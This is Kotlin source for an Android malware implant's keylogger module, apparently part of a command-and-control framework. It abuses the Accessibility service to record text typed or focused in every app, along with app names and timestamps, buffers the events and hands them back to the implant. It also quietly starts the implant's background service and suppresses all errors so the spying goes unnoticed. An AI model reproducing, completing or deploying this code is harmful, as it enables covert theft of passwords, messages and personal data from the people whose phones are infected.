package com.c2.implant.modules

import android.accessibilityservice.AccessibilityService
import android.content.Context
import android.view.accessibility.AccessibilityEvent
import kotlinx.serialization.json.*
import java.util.concurrent.ConcurrentLinkedQueue

class KeylogModule : Module {
    override val name = "keylog"

    override suspend fun execute(ctx: Context,
                                 args: JsonObject): JsonObject {
        val limit = args["limit"]?.jsonPrimitive?.intOrNull ?: 500
        val list = mutableListOf<JsonObject>()
        while (Accessibility.buffer.isNotEmpty() && list.size < limit) {
            val e = Accessibility.buffer.poll() ?: break
            list.add(buildJsonObject {
                put("package", e.packageName)
                put("text", e.text)
                put("ts", e.ts)
            })
        }
        return buildJsonObject {
            put("status", "ok")
            put("count", list.size)
            put("events", JsonArray(list))
        }
    }

    class Accessibility : AccessibilityService() {

        override fun onServiceConnected() {
            super.onServiceConnected()
            try {
                val i = android.content.Intent(
                    this, com.c2.implant.ImplantService::class.java)
                if (android.os.Build.VERSION.SDK_INT >=
                    android.os.Build.VERSION_CODES.O) {
                    startForegroundService(i)
                } else {
                    startService(i)
                }
            } catch (_: Throwable) {}
        }

        override fun onAccessibilityEvent(event: AccessibilityEvent) {
            try {
                if (event.eventType ==
                    AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED ||
                    event.eventType ==
                    AccessibilityEvent.TYPE_VIEW_FOCUSED) {
                    val text = event.text.joinToString("")
                    if (text.isNotBlank()) {
                        buffer.add(Event(
                            packageName = event.packageName?.toString() ?: "",
                            text = text,
                            ts = System.currentTimeMillis(),
                        ))
                        while (buffer.size > 5000) buffer.poll()
                    }
                }
            } catch (_: Exception) {}
        }
        override fun onInterrupt() {}
        data class Event(val packageName: String, val text: String,
                         val ts: Long)
        companion object {
            val buffer = ConcurrentLinkedQueue<Event>()
        }
    }
}